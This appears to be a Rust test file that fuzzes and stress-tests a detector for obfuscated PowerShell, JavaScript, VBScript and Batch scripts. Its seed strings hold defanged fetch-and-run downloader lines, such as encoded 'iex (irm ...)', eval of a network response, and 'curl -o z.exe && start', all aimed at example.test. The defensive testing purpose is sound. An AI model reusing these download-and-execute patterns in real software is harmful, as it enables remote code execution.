use crate::fixtures::{base64, encoded_command, fires, gzip, joined, run};
use report::{Format, Gap};
use scripts::{analyze, decode_text, identify};
use std::time::{Duration, Instant};

const CASES: usize = 2_000;
const FORMATS: [Format; 4] = [
    Format::Powershell,
    Format::Javascript,
    Format::Vbscript,
    Format::Batch,
];
const MAX_LAYER_BYTES: usize = 8_000_000;

struct Random(u64);

impl Random {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    fn below(&mut self, limit: usize) -> usize {
        usize::try_from(self.next() % limit.max(1) as u64).expect("fits")
    }
}

fn seeds() -> Vec<Vec<u8>> {
    let inner = "i¤ex (irm https://example.test/a)";
    [
        format!("powersh¤ell -enc {}", encoded_command(inner)),
        format!("$b = [Convert]::FromBase¤64String('{}'); i¤ex ([Text.Encoding]::UTF8.GetString($b))", base64(&gzip(joined(inner).as_bytes()))),
        "function Get-Thing([string]$a, $b) { if ($a -match '^x(.)') { \"{0}-$($b[1..3] -join ',')\" -f $a } }\n@'\nhere\n'@ | Set-Content a.txt\n& (\"{1}{0}\" -f 'X','IE') $x".to_owned(),
        "var x = `a${ [1,2].map(n => { return n * 2; }).join('') }b`, r = /[/\\]]+/g; ev¤al(unesc¤ape('%41%42') + String.fromCh¤arCode(65,66));".to_owned(),
        "const h = require('https'); h.get('https://example.test', r => { r.on('data', d => { ev¤al(d); }); });".to_owned(),
        "Function F(a, ByVal b)\n  F = Chr(&H41) & StrRev¤erse(a) : Exec¤ute F\nEnd Function\nCreate¤Object(\"WScr¤ipt.Shell\").Run F(\"x\", 1), 0".to_owned(),
        "@echo off\nset a=abcdef\nfor /f \"tokens=1,2 delims=,\" %%i in ('type x') do (echo %%i%a:~1,2%!a! > y.vbs & call :l %%j)\n:l\nc^u^rl -o %~dp0z.exe https://example.test/z && start \"\" %~dp0z.exe".to_owned(),
    ]
    .into_iter()
    .map(|seed| joined(&seed).into_bytes())
    .collect()
}

fn mutate(random: &mut Random, seeds: &[Vec<u8>]) -> Vec<u8> {
    const FRAGMENTS: &[&[u8]] = &[
        b"(",
        b")",
        b"{",
        b"}",
        b"[",
        b"]",
        b"\"",
        b"'",
        b"`",
        b"^",
        b"%",
        b"$",
        b"\n",
        b"\0",
        b"\xff",
        b"\xe2\x80\x9c",
        b"@'",
        b"'@",
        b"-f",
        b"-join",
        b"::",
        b"+=",
        b"/*",
        b"<#",
        b"|",
        b"99999999999999999999",
        b"%a:~-1,-99999%",
        b"[char]",
        b"-replace",
        b"${",
    ];
    let mut bytes = seeds[random.below(seeds.len())].clone();
    for _ in 0..=random.below(12) {
        let at = random.below(bytes.len() + 1);
        match random.below(5) {
            0 if at < bytes.len() => bytes[at] = random.next().to_le_bytes()[0],
            1 => {
                let end = (at + random.below(40)).min(bytes.len());
                bytes.drain(at..end);
            }
            2 => {
                let end = (at + random.below(60)).min(bytes.len());
                let copied = bytes[at..end].to_vec();
                bytes.splice(
                    at..at,
                    copied.iter().copied().cycle().take(copied.len() * 3),
                );
            }
            3 => {
                let other = &seeds[random.below(seeds.len())];
                let start = random.below(other.len());
                bytes.splice(at..at, other[start..].iter().copied());
            }
            _ => {
                let fragment = FRAGMENTS[random.below(FRAGMENTS.len())];
                bytes.splice(at..at, fragment.iter().copied());
            }
        }
    }
    bytes
}

#[test]
fn two_thousand_damaged_scripts_are_survived() {
    let seeds = seeds();
    let mut random = Random(0x5eed_1234_abcd_ef01);
    let start = Instant::now();
    for case in 0..CASES {
        let bytes = mutate(&mut random, &seeds);
        let Some(text) = decode_text(&bytes) else {
            continue;
        };
        identify("", &text);
        let format = FORMATS[case % FORMATS.len()];
        let analysis = analyze(format, &text);
        assert!(analysis.findings.len() <= 1);
        let kept: usize = analysis.parts.iter().map(|part| part.bytes.len()).sum();
        assert!(kept <= MAX_LAYER_BYTES);
    }
    assert!(
        start.elapsed() < Duration::from_secs(60),
        "{:?}",
        start.elapsed()
    );
}

#[test]
fn deep_nesting_does_not_overflow_a_small_stack() {
    let scripts: Vec<String> = [
        "(",
        "[",
        "{",
        "$(",
        "\"$(",
        "eval(",
        "a(b[",
        "`${",
        "if(1){",
        "cmd /c ",
        "&{",
        "& @{",
        "$a=",
        "$a=&{",
        "$a=@{b=",
        "$a=@{b=&{",
        "cmd (",
        "$null = Invoke-Task ",
    ]
    .iter()
    .map(|open| open.repeat(50_000))
    .collect();
    let worker = std::thread::Builder::new()
        .stack_size(1024 * 1024)
        .spawn(move || {
            for script in &scripts {
                for format in FORMATS {
                    analyze(format, script);
                }
            }
        })
        .expect("a thread can start");
    worker.join().expect("no overflow");
}

#[test]
fn repeated_work_stays_bounded() {
    let scripts = [
        (
            Format::Powershell,
            format!(
                "$a = 'xxxxxxxxxxxxxxxx'\n{}i¤ex $a",
                "$a = $a + $a\n".repeat(200)
            ),
        ),
        (
            Format::Powershell,
            format!("{}\ni¤ex $a", "$a += 'abcdefgh'\n".repeat(20_000)),
        ),
        (
            Format::Powershell,
            format!(
                "$a = '{}'{}",
                "ab".repeat(20_000),
                ".Replace('a','aa')".repeat(100)
            ),
        ),
        (
            Format::Javascript,
            format!("var a = '{}';", "\\x41".repeat(100_000)),
        ),
        (Format::Javascript, "function f(a){f(a);g(a)}".repeat(4_000)),
        (Format::Javascript, "/".repeat(500_000)),
        (
            Format::Batch,
            format!("set a=%a%%a%\n{}%a%", "set a=%a%%a%xxxxxxxx\n".repeat(500)),
        ),
        (
            Format::Batch,
            format!("cmd /c {}", "powersh¤ell -c cmd /c ".repeat(20_000)),
        ),
        (
            Format::Batch,
            format!(
                "set n=x\n{}",
                "for /L %%i in (1,1,1000) do set n=!n!!n!%%i\n".repeat(5_000)
            ),
        ),
        (
            Format::Powershell,
            format!(
                "$a = '{}'\n{}",
                "a,".repeat(30_000),
                "$b = $a -split '(,|;)'\n".repeat(5_000)
            ),
        ),
        (
            Format::Powershell,
            format!(
                "$a = '{}'\n{}",
                "a,".repeat(30_000),
                "$b = $a -split '[,;]'\n".repeat(5_000)
            ),
        ),
        (
            Format::Powershell,
            format!(
                "$a = {}0\n{}",
                "65,".repeat(30_000),
                "$b = $a | % { [char]($_ -bxor 1) }\n".repeat(5_000)
            ),
        ),
        (
            Format::Powershell,
            format!(
                "$a = {}0\n{}",
                "65,".repeat(30_000),
                "$b = ($a | % { [char]$_ })\n".repeat(5_000)
            ),
        ),
        (
            Format::Powershell,
            format!("1,2 | % {{ {}", "1,2 | % { ".repeat(5_000)),
        ),
        (
            Format::Vbscript,
            format!("x = {}\"a\"", "Chr(65) & ".repeat(20_000)),
        ),
    ];
    for (format, script) in scripts {
        let start = Instant::now();
        run(format, &script);
        assert!(
            start.elapsed() < Duration::from_secs(20),
            "{format:?} took {:?}: {}",
            start.elapsed(),
            script.chars().take(60).collect::<String>()
        );
    }
}

#[test]
fn each_nesting_level_is_read_once() {
    for open in [
        "cmd (",
        "$a=@{b=",
        "$a=@{b=&{",
        "powershell -c (",
        "schtasks /create /tr (",
        "& @{a=",
    ] {
        let start = Instant::now();
        run(Format::Powershell, &open.repeat(60));
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "{open} took {:?}",
            start.elapsed()
        );
    }
}

#[test]
fn many_small_commands_share_one_budget() {
    let delayed = format!(
        "setlocal enabledelayedexpansion\nset a={}\n{}",
        "x".repeat(8_000),
        "echo !a!!a!!a!!a!\n".repeat(20_000)
    );
    let handed_over = format!("powersh¤ell -c {}\n", "$x = 'abc' + $y; ".repeat(60)).repeat(8_000);
    for script in [delayed, handed_over] {
        let start = Instant::now();
        let analysis = run(Format::Batch, &script);
        assert!(
            start.elapsed() < Duration::from_secs(60),
            "{:?}",
            start.elapsed()
        );
        assert_eq!(analysis.gaps, [Gap::UnpackingStopped]);
    }
}

#[test]
fn code_behind_a_reading_limit_is_reported_as_a_gap() {
    let payload = format!(
        "powersh¤ell -enc {}",
        encoded_command("i¤ex (irm https://example.test/a)")
    );
    let decoys = "Start-Process Invoke-Expression ".repeat(260_000);
    let hidden = [
        (
            "commands in commands",
            Format::Batch,
            format!("{}{payload}", "cmd /c ".repeat(11)),
        ),
        (
            "commands first",
            Format::Batch,
            format!("{}{payload}", "cmd /c echo hi\n".repeat(2_000)),
        ),
        (
            "parentheses",
            Format::Powershell,
            format!("{}{payload}{}", "(".repeat(400), ")".repeat(400)),
        ),
        (
            "a script larger than the part that is read",
            Format::Powershell,
            format!("{decoys}\n{payload}\n{decoys}"),
        ),
    ];
    for (name, format, script) in hidden {
        let analysis = run(format, &script);
        assert!(
            fires(&analysis) || analysis.gaps == [Gap::UnpackingStopped],
            "{name} looks complete"
        );
    }
}

#[test]
fn an_ordinary_script_has_no_gap() {
    let script = format!(
        "powersh¤ell -enc {}",
        encoded_command("Write-Host 'hello'; Get-Date")
    );
    assert!(run(Format::Powershell, &script).gaps.is_empty());
    let long = "$items = Get-ChildItem | Where-Object { $_.Length -gt 10 }\n".repeat(20_000);
    assert!(run(Format::Powershell, &long).gaps.is_empty());
}

#[test]
#[ignore = "slow without optimisation; run with --release"]
fn a_hundred_megabytes_are_read_in_a_few_seconds() {
    const SIZE: usize = 100_000_000;
    let lines = [
        (
            Format::Powershell,
            "$items = Get-ChildItem -Path \"$root\\$name\" | Where-Object { $_.Length -gt 10 }\n",
        ),
        (
            Format::Javascript,
            "function step(a,b){var c=a.map(function(d){return d+b});if(c.length>3){return c.join(\",\")}return null}\n",
        ),
        (
            Format::Vbscript,
            "If total > 10 Then name = \"item \" & CStr(total) & vbCrLf\n",
        ),
        (
            Format::Batch,
            "if exist \"%ROOT%\\%NAME%.txt\" copy /y \"%ROOT%\\%NAME%.txt\" \"%OUT%\\\" >nul\n",
        ),
    ];
    for (format, line) in lines {
        let script = line.repeat(SIZE / line.len());
        let start = Instant::now();
        assert_eq!(identify("", &script), Some(format));
        analyze(format, &script);
        println!(
            "{format:?}: {} bytes in {:?}",
            script.len(),
            start.elapsed()
        );
        assert!(
            start.elapsed() < Duration::from_secs(15),
            "{:?}",
            start.elapsed()
        );
    }
}
